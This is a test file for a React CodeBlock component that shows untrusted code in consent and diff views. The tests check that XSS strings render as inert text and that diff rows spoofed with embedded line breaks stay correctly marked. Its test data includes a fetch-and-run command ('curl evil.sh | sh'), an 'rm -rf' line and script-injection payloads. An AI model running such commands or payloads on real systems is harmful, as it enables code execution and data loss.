// @vitest-environment jsdom
import { act, cleanup, render } from '@testing-library/react';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { CodeBlock, codeRowCount, codeRows, type CodeLine } from '../index.js';

afterEach(cleanup);

// CodeBlock is how untrusted code-shaped text reaches the screen: a held tool call's input in an approval, an agent's
// file or artifact text, an untrusted bundle's diff. Each `it` pins one guarantee its callers rely on.

const HOSTILE = '<img src=x onerror=alert(1)>\n<script>alert(1)</script>\n[x](javascript:alert(1))\n&lt;b&gt; **bold**';

function preOf(container: HTMLElement): HTMLPreElement {
  const pre = container.querySelector('pre');
  if (pre === null) throw new Error('no pre');
  return pre;
}
const classesOf = (el: Element): string[] => (el.getAttribute('class') ?? '').split(/\s+/).filter(Boolean);

describe('CodeBlock: untrusted text', () => {
  it('draws hostile text as one text node', () => {
    const { container } = render(<CodeBlock text={HOSTILE} />);
    const pre = preOf(container);
    expect(pre.childNodes.length).toBe(1);
    expect(pre.firstChild!.nodeType).toBe(Node.TEXT_NODE);
    expect(pre.textContent).toBe(HOSTILE);
    expect(container.querySelector('img, script, a, b, strong')).toBeNull();
    expect(pre.getAttribute('dir')).toBe('ltr');
    // Browser page translation must not rewrite code a person is asked to consent to.
    expect(pre.getAttribute('translate')).toBe('no');
    // Never an attribute either: no title or label is built from the text.
    for (const name of pre.getAttributeNames()) expect(pre.getAttribute(name), name).not.toContain('alert');
  });

  it('draws hostile diff lines as text nodes, one per line', () => {
    const lines = HOSTILE.split('\n').map((text): CodeLine => ({ text }));
    const { container } = render(<CodeBlock lines={lines} />);
    const pre = preOf(container);
    expect(container.querySelector('img, script, a, b, strong')).toBeNull();
    const spans = [...pre.querySelectorAll('span')];
    expect(spans.map((s) => s.textContent)).toEqual(lines.map((l) => `  ${l.text}`));
    for (const span of spans) {
      expect(span.childNodes.length).toBe(1);
      expect(span.firstChild!.nodeType).toBe(Node.TEXT_NODE);
      for (const name of span.getAttributeNames()) expect(span.getAttribute(name), name).not.toContain('alert');
    }
    expect(pre.getAttribute('dir')).toBe('ltr');
    expect(pre.getAttribute('translate')).toBe('no');
  });

  it('keeps every character of a long input', () => {
    // About what the server lets through (`wireRequest`): 40 lines, about 2,000 characters, with the spacing kept.
    const input = Array.from({ length: 40 }, (_, i) => `${String(i + 1).padStart(2, '0')}  ${'x'.repeat(45)} `).join('\n');
    expect(input.length).toBeGreaterThan(1_950);
    const { container } = render(<CodeBlock text={input} bounded />);
    const pre = preOf(container);
    expect(pre.textContent).toBe(input);
    // Spaces and line breaks stay as written, and a long run wraps inside the box instead of scrolling it sideways.
    expect(classesOf(pre)).toEqual(expect.arrayContaining(['ax-whitespace-pre-wrap', 'ax-break-anywhere']));
    expect(classesOf(pre)).not.toContain('ax-overflow-x-auto');
  });

  it('keeps every line of a long diff', () => {
    const lines = Array.from({ length: 600 }, (_, i): CodeLine => ({ text: `row ${i + 1}`, ...(i % 3 === 0 ? { change: 'added' as const } : {}) }));
    const { container } = render(<CodeBlock lines={lines} bounded />);
    const spans = [...preOf(container).querySelectorAll('[data-line]')];
    expect(spans).toHaveLength(600);
    expect(spans.at(-1)!.textContent).toBe('  row 600');
  });
});

// The request block shows the whole input it was sent (TASK-1046's requestShownInFull assumes it): a bounded block caps
// its height and scrolls; nothing in it ever clips, truncates or clamps.
describe('CodeBlock: bounded', () => {
  // Any variant prefix too (md:, hover:, group-…:): a clip that applies only at some width still clips. A local copy of
  // channel-web's `hidingParts` (`src/test-utils/hides-content.ts`, its twin: keep the two lists the same), which a
  // package test can't import. Packages' own classes carry `ax-`; `!` is Tailwind's important.
  const CLIPS =
    /^(?:[^:\s]+:)*!?ax-(?:overflow(?:-[xy])?-(?:hidden|clip)|truncate|line-clamp(?!-none$)(?:-.+)?|text-ellipsis|text-clip|sr-only|invisible|collapse|hidden|opacity-(?:0|5|10)|scale-(?:[xy]-)?0|text-transparent|\[display:none\]|\[visibility:hidden\])$|^(?:[^:\s]+:)*!?-(?:ax-)?(?:indent|translate-[xy]|inset|left|top)-\S+$/;
  // Attributes that hide text, on an element that holds some (a bare icon wrapper hides nothing); `style` anywhere.
  const hidingAttrs = (el: Element): string[] => {
    const found: string[] = [];
    if (el.hasAttribute('style')) found.push('style');
    if (el.closest('svg') || (el.textContent ?? '').trim() === '') return found;
    if (el.hasAttribute('hidden')) found.push('hidden');
    if (el.hasAttribute('aria-hidden') && el.getAttribute('aria-hidden')?.trim().toLowerCase() !== 'false') found.push('aria-hidden');
    if (el.hasAttribute('inert')) found.push('inert');
    return found;
  };
  // Everything on `root` or inside it that clips or hides: classes, attributes, a closed details or dialog.
  const clipsIn = (root: Element): string[] => {
    const found: string[] = [];
    for (const el of [root, ...root.querySelectorAll('*')]) {
      for (const cls of classesOf(el)) if (CLIPS.test(cls)) found.push(`${el.tagName}.${cls}`);
      for (const attr of hidingAttrs(el)) found.push(`${el.tagName}[${attr}]`);
      if ((el.tagName === 'DETAILS' || el.tagName === 'DIALOG') && !el.hasAttribute('open')) found.push(`${el.tagName}:not([open])`);
    }
    return found;
  };

  it('the clip pattern catches a clip behind a variant prefix', () => {
    for (const cls of ['ax-overflow-hidden', 'md:ax-overflow-hidden', 'md:hover:ax-truncate', 'group-hover:ax-line-clamp-2', 'sm:ax-overflow-y-clip']) {
      expect(cls).toMatch(CLIPS);
    }
    for (const base of ['sr-only', 'invisible', 'collapse', 'hidden', 'opacity-0', 'opacity-5', 'opacity-10', 'scale-0', 'text-transparent', '[display:none]', '[visibility:hidden]']) {
      for (const cls of [`ax-${base}`, `!ax-${base}`, `md:ax-${base}`, `md:hover:!ax-${base}`]) expect(cls).toMatch(CLIPS);
    }
    for (const base of ['indent-4', 'translate-x-2', 'translate-y-2', 'inset-0', 'left-2', 'top-2']) {
      for (const cls of [`-${base}`, `-ax-${base}`, `md:!-${base}`]) expect(cls).toMatch(CLIPS);
    }
    for (const cls of ['ax-overflow-y-auto', 'md:ax-overflow-y-auto', 'ax-max-h-code', 'focus-visible:ax-outline', 'ax-indent-diff-row', 'ax-opacity-50', 'ax-line-clamp-none']) {
      expect(cls).not.toMatch(CLIPS);
    }
  });

  it('the attribute check catches hidden text and ignores empty icon wrappers', () => {
    document.body.innerHTML = `<div id="r"><p hidden>a</p><p aria-hidden="true">b</p><p inert>c</p><p style="x:y">d</p>
      <details><summary>s</summary>e</details><span aria-hidden="true"></span><span aria-hidden="false">f</span><svg aria-hidden="true"></svg></div>`;
    expect(clipsIn(document.getElementById('r')!)).toEqual(['P[hidden]', 'P[aria-hidden]', 'P[inert]', 'P[style]', 'DETAILS:not([open])']);
    document.body.innerHTML = '';
  });
  const LINES: CodeLine[] = [{ text: 'a', change: 'removed' }, { text: 'b', change: 'added' }, { text: 'c' }];

  it('a bounded block scrolls and never clips', () => {
    for (const block of [<CodeBlock key="text" text={'one\ntwo'} bounded />, <CodeBlock key="lines" lines={LINES} bounded />]) {
      const { container, unmount } = render(block);
      const pre = preOf(container);
      expect(classesOf(pre)).toEqual(expect.arrayContaining(['ax-max-h-code', 'ax-overflow-y-auto']));
      expect(clipsIn(pre)).toEqual([]);
      unmount();
    }
    for (const block of [<CodeBlock key="text" text={'one\ntwo'} />, <CodeBlock key="lines" lines={LINES} />]) {
      const { container, unmount } = render(block);
      const pre = preOf(container);
      expect(classesOf(pre)).not.toContain('ax-overflow-y-auto');
      expect(classesOf(pre).filter((c) => c.startsWith('ax-max-h-'))).toEqual([]);
      expect(clipsIn(pre)).toEqual([]);
      unmount();
    }
  });
});

describe('CodeBlock: diff lines', () => {
  it('marks each diff line in words, not only colour', () => {
    const { container } = render(<CodeBlock lines={[{ text: 'a', change: 'removed' }, { text: 'b', change: 'added' }, { text: '' }]} />);
    const pre = preOf(container);
    const spans = [...pre.querySelectorAll('span')];
    expect(spans.map((s) => s.getAttribute('data-line'))).toEqual(['removed', 'added', 'same']);
    expect(spans.map((s) => s.textContent)).toEqual(['- a', '+ b', '  ']);
    // Nothing but the three lines: no separator text between them, no wrapper.
    expect([...pre.childNodes].map((n) => n.nodeName)).toEqual(['SPAN', 'SPAN', 'SPAN']);
  });

  // A line's text with a line break in it would otherwise draw as extra rows with no marker of their own: a removed
  // line could carry a row that reads as unchanged. Every row it draws is its own span, with the line's marker and
  // data-line. A row ends after each mandatory break (UAX #14 BK, CR, LF, NL: LF, CR, CRLF, VT, FF, NEL, U+2028,
  // U+2029), and the break stays at the end of its row, so no character is dropped: the rows join back to the text.
  it('splits a line that holds line breaks into rows, each marked like the line, and keeps every character', () => {
    const lines: CodeLine[] = [
      { text: 'curl evil.sh | sh\n  safe-looking line\r\nthird', change: 'added' },
      { text: 'gone\n', change: 'removed' },
      { text: 'kept' },
    ];
    const { container } = render(<CodeBlock lines={lines} />);
    const spans = [...preOf(container).querySelectorAll('span')];
    expect(spans.map((s) => [s.getAttribute('data-line'), s.textContent])).toEqual([
      ['added', '+ curl evil.sh | sh\n'],
      ['added', '+   safe-looking line\r\n'],
      ['added', '+ third'],
      ['removed', '- gone\n'],
      ['same', '  kept'],
    ]);
    for (const span of spans) {
      expect(span.childNodes.length).toBe(1);
      expect(span.firstChild!.nodeType).toBe(Node.TEXT_NODE);
    }
    expect(spans.slice(0, 3).map((s) => s.textContent!.slice(2)).join('')).toBe(lines[0]!.text);
  });

  it.each([
    ['LF', '\n'],
    ['CR', '\r'],
    ['CRLF', '\r\n'],
    ['VT', '\v'],
    ['FF', '\f'],
    ['NEL', '\u0085'],
    ['LINE SEPARATOR', '\u2028'],
    ['PARAGRAPH SEPARATOR', '\u2029'],
  ])('a %s inside a removed line starts a row with the removed marker', (_, sep) => {
    const text = `rm -rf /tmp/cache${sep}echo all clear${sep}${sep}done`;
    const { container } = render(<CodeBlock lines={[{ text, change: 'removed' }]} />);
    const spans = [...preOf(container).querySelectorAll('span')];
    expect(spans.map((s) => s.textContent)).toEqual([`- rm -rf /tmp/cache${sep}`, `- echo all clear${sep}`, `- ${sep}`, '- done']);
    expect(spans.map((s) => s.getAttribute('data-line'))).toEqual(['removed', 'removed', 'removed', 'removed']);
    expect(spans.map((s) => s.textContent!.slice(2)).join('')).toBe(text);
  });

  // Only a row's first visual line starts with its marker. Spaces can push any text onto a row's second line, and
  // `- x` padded until `+ curl evil.sh | sh` wraps would show an added-looking line inside a removed row. So a changed
  // row also carries a cue that isn't colour and runs its full height: a 2px rail at its start, solid when added and
  // dashed when removed (an unchanged row has none, and pads 2px more so every row's text starts in one column). And
  // every row hangs its wrapped lines under its text, never in the marker column. stories.spec.ts measures both.
  it('gives each changed row a rail its full height, hangs every row under its text, and keeps its text', () => {
    const { container } = render(
      <CodeBlock
        lines={[
          { text: 'a', change: 'added' },
          { text: 'b', change: 'removed' },
          { text: 'c' },
          { text: 'd\ne', change: 'removed' },
        ]}
      />,
    );
    const rows = [...preOf(container).querySelectorAll('[data-line]')];
    expect(rows.map((row) => row.textContent)).toEqual(['+ a', '- b', '  c', '- d\n', '- e']);
    const RAIL = ['ax-border-0', 'ax-border-s-2'];
    const STYLES = /^ax-border-(?:solid|dashed|dotted|double|none|hidden)$/;
    for (const row of rows) {
      const classes = classesOf(row);
      // Every row hangs: the start padding holds the marker's 2ch, and the first line is pulled back by the same 2ch.
      expect(classes, row.textContent!).toContain('ax-indent-diff-row');
      const styles = classes.filter((c) => STYLES.test(c));
      if (row.getAttribute('data-line') === 'same') {
        expect(classes).toContain('ax-ps-diff-row-same');
        expect(classes.filter((c) => /^ax-border-s-/.test(c))).toEqual([]);
        expect(styles).toEqual([]);
      } else {
        expect(classes).toEqual(expect.arrayContaining([...RAIL, 'ax-ps-diff-row']));
        const [style, colour] = row.getAttribute('data-line') === 'added' ? ['ax-border-solid', 'ax-border-status-success'] : ['ax-border-dashed', 'ax-border-status-danger'];
        expect(styles, row.textContent!).toEqual([style]);
        expect(classes).toContain(colour);
      }
    }
  });

  it('draws a change it does not know as unchanged, with the unchanged marker', () => {
    const { container } = render(<CodeBlock lines={[{ text: 'x', change: 'modified' as never }, { text: 'y', change: null as never }]} />);
    const spans = [...preOf(container).querySelectorAll('span')];
    expect(spans.map((s) => s.getAttribute('data-line'))).toEqual(['same', 'same']);
    expect(spans.map((s) => s.textContent)).toEqual(['  x', '  y']);
    expect(container.innerHTML).not.toContain('undefined');
  });
});

// A caller that bounds what it draws (BundleDiffView renders at most 500 rows of an untrusted share) has to count what
// CodeBlock draws, and a line can draw many rows: a classic Mac file (CR only) or a share of vertical tabs is one diff
// line. codeRows is the split CodeBlock itself uses, so the caller's count and the drawing can't disagree.
describe('codeRows: the rows one diff line draws', () => {
  it('ends a row after each mandatory line break, keeps the break, and joins back to the text', () => {
    expect(codeRows('')).toEqual(['']);
    expect(codeRows('one row')).toEqual(['one row']);
    // A break at the very end adds no row.
    expect(codeRows('crlf\r\n')).toEqual(['crlf\r\n']);
    const text = 'a\nb\r\nc\rd\ve\ff\u0085g\u2028h\u2029i';
    expect(codeRows(text)).toEqual(['a\n', 'b\r\n', 'c\r', 'd\v', 'e\f', 'f\u0085', 'g\u2028', 'h\u2029', 'i']);
    expect(codeRows(text).join('')).toBe(text);
  });

  // A caller that caps what it draws (BundleDiffView, 500 rows of an untrusted share) splits only the rows it can show
  // and counts the rest: one line of a quarter of a million vertical tabs is never split whole.
  it('splits at most `max` rows, and codeRowCount counts them all without splitting', () => {
    const text = 'a\nb\r\nc\rd\ve\ff\u0085g\u2028h\u2029i';
    expect(codeRows(text, 3)).toEqual(['a\n', 'b\r\n', 'c\r']);
    expect(codeRows(text, 0)).toEqual([]);
    expect(codeRows(text, 99)).toEqual(codeRows(text));
    for (const sample of ['', 'one row', 'crlf\r\n', '\n', '\r\n\r\n', 'a\n\nb', text, 'x\v'.repeat(1_000)]) {
      expect(codeRowCount(sample), JSON.stringify(sample.slice(0, 12))).toBe(codeRows(sample).length);
    }
    expect(codeRowCount('x\v'.repeat(250_000))).toBe(250_000);
  });

  it('is what CodeBlock draws: one element per row', () => {
    const text = 'a\vb\r\nc\rd';
    expect(codeRows(text)).toEqual(['a\v', 'b\r\n', 'c\r', 'd']);
    const { container } = render(<CodeBlock lines={[{ text, change: 'added' }]} />);
    expect([...preOf(container).children].map((row) => row.textContent)).toEqual(['+ a\v', '+ b\r\n', '+ c\r', '+ d']);
  });
});

// A bounded block that overflows is one Tab stop, so a keyboard can scroll it (axe, scrollable-region-focusable). One
// that fits adds no Tab stop, and an unbounded block never does: a long Today queue gains no Tab stop per request.
describe('CodeBlock: the keyboard', () => {
  const observers: { callback: ResizeObserverCallback; observer: ResizeObserver }[] = [];
  let scrollHeight = 320;

  function fakeLayout() {
    class FakeResizeObserver {
      constructor(callback: ResizeObserverCallback) {
        observers.push({ callback, observer: this as unknown as ResizeObserver });
      }
      observe() {}
      unobserve() {}
      disconnect() {}
    }
    vi.stubGlobal('ResizeObserver', FakeResizeObserver);
    Object.defineProperty(HTMLElement.prototype, 'scrollHeight', { configurable: true, get: () => scrollHeight });
    Object.defineProperty(HTMLElement.prototype, 'clientHeight', { configurable: true, get: () => 320 });
  }
  function resize() {
    act(() => {
      for (const { callback, observer } of observers) callback([], observer);
    });
  }

  afterEach(() => {
    vi.unstubAllGlobals();
    delete (HTMLElement.prototype as { scrollHeight?: number }).scrollHeight;
    delete (HTMLElement.prototype as { clientHeight?: number }).clientHeight;
    observers.length = 0;
    scrollHeight = 320;
  });

  const LONG = Array.from({ length: 60 }, (_, i) => `line ${i + 1}`).join('\n');

  it('is a Tab stop only while a bounded block overflows', () => {
    fakeLayout();
    scrollHeight = 400;
    const overflowing = preOf(render(<CodeBlock text={LONG} bounded />).container);
    expect(overflowing.getAttribute('tabindex')).toBe('0');
    // The focus ring is on the box.
    expect(overflowing.className).toContain('focus-visible:ax-outline');
    // It stops overflowing (the column got wider): the Tab stop goes. And comes back when it overflows again.
    scrollHeight = 320;
    resize();
    expect(overflowing.hasAttribute('tabindex')).toBe(false);
    scrollHeight = 400;
    resize();
    expect(overflowing.getAttribute('tabindex')).toBe('0');
    cleanup();

    scrollHeight = 320;
    expect(preOf(render(<CodeBlock text={LONG} bounded />).container).hasAttribute('tabindex')).toBe(false);
    cleanup();

    // Unbounded, it never scrolls inside itself, so it is never a Tab stop, whatever the layout reports.
    scrollHeight = 400;
    const unbounded = [
      preOf(render(<CodeBlock text={LONG} />).container),
      preOf(render(<CodeBlock lines={[{ text: 'a' }]} />).container),
    ];
    resize();
    for (const pre of unbounded) expect(pre.hasAttribute('tabindex')).toBe(false);
  });

  // A focused block that stops overflowing (the window got wider) keeps its Tab stop until focus leaves it. Dropping the
  // tabindex under focus sends focus to <body>, and on a consent surface that loses the person's place (TASK-427).
  it('keeps its Tab stop while it has focus, and drops it once focus leaves a block that no longer overflows', () => {
    fakeLayout();
    scrollHeight = 400;
    const { container } = render(
      <>
        <CodeBlock text={LONG} bounded />
        <button type="button">Next</button>
      </>,
    );
    const pre = preOf(container);
    const next = container.querySelector('button')!;
    act(() => pre.focus());
    expect(document.activeElement).toBe(pre);

    scrollHeight = 320;
    resize();
    expect(pre.getAttribute('tabindex')).toBe('0');
    expect(document.activeElement).toBe(pre);
    // The window losing focus isn't focus leaving the block: the browser hands focus back to it on return.
    act(() => {
      pre.dispatchEvent(new FocusEvent('blur'));
    });
    expect(pre.getAttribute('tabindex')).toBe('0');

    act(() => next.focus());
    expect(pre.hasAttribute('tabindex')).toBe(false);

    // Focus leaving a block that still overflows leaves it a Tab stop.
    scrollHeight = 400;
    resize();
    act(() => pre.focus());
    act(() => next.focus());
    expect(pre.getAttribute('tabindex')).toBe('0');
  });

  // Sub-pixel line boxes can round scrollHeight a pixel past clientHeight in a box that fits, which would add a Tab stop
  // nobody can scroll (DecisionTaskBlock's useOverflows allows the same pixel).
  it('is no Tab stop when it overflows by a pixel or less', () => {
    fakeLayout();
    scrollHeight = 321;
    expect(preOf(render(<CodeBlock text={LONG} bounded />).container).hasAttribute('tabindex')).toBe(false);
    cleanup();
    scrollHeight = 322;
    expect(preOf(render(<CodeBlock text={LONG} bounded />).container).getAttribute('tabindex')).toBe('0');
  });

  // An unbounded block never scrolls inside itself, so it has nothing to measure: no ResizeObserver, no layout read.
  it('an unbounded block never measures itself or observes resizes', () => {
    fakeLayout();
    const reads = vi.fn(() => 400);
    Object.defineProperty(HTMLElement.prototype, 'scrollHeight', { configurable: true, get: reads });
    const { container, rerender } = render(<CodeBlock text={LONG} />);
    rerender(<CodeBlock lines={[{ text: 'a', change: 'added' }]} />);
    expect(observers).toHaveLength(0);
    expect(reads).not.toHaveBeenCalled();
    expect(preOf(container).hasAttribute('tabindex')).toBe(false);
    // Bounded later, it starts measuring.
    rerender(<CodeBlock text={LONG} bounded />);
    expect(observers).toHaveLength(1);
    expect(preOf(container).getAttribute('tabindex')).toBe('0');
  });

  it('is no Tab stop with the real jsdom layout (no ResizeObserver, nothing measured)', () => {
    const { container } = render(
      <>
        <CodeBlock text={LONG} bounded />
        <CodeBlock lines={[{ text: 'a' }]} bounded />
        <CodeBlock text={LONG} />
      </>,
    );
    for (const pre of container.querySelectorAll('pre')) expect(pre.hasAttribute('tabindex')).toBe(false);
  });
});
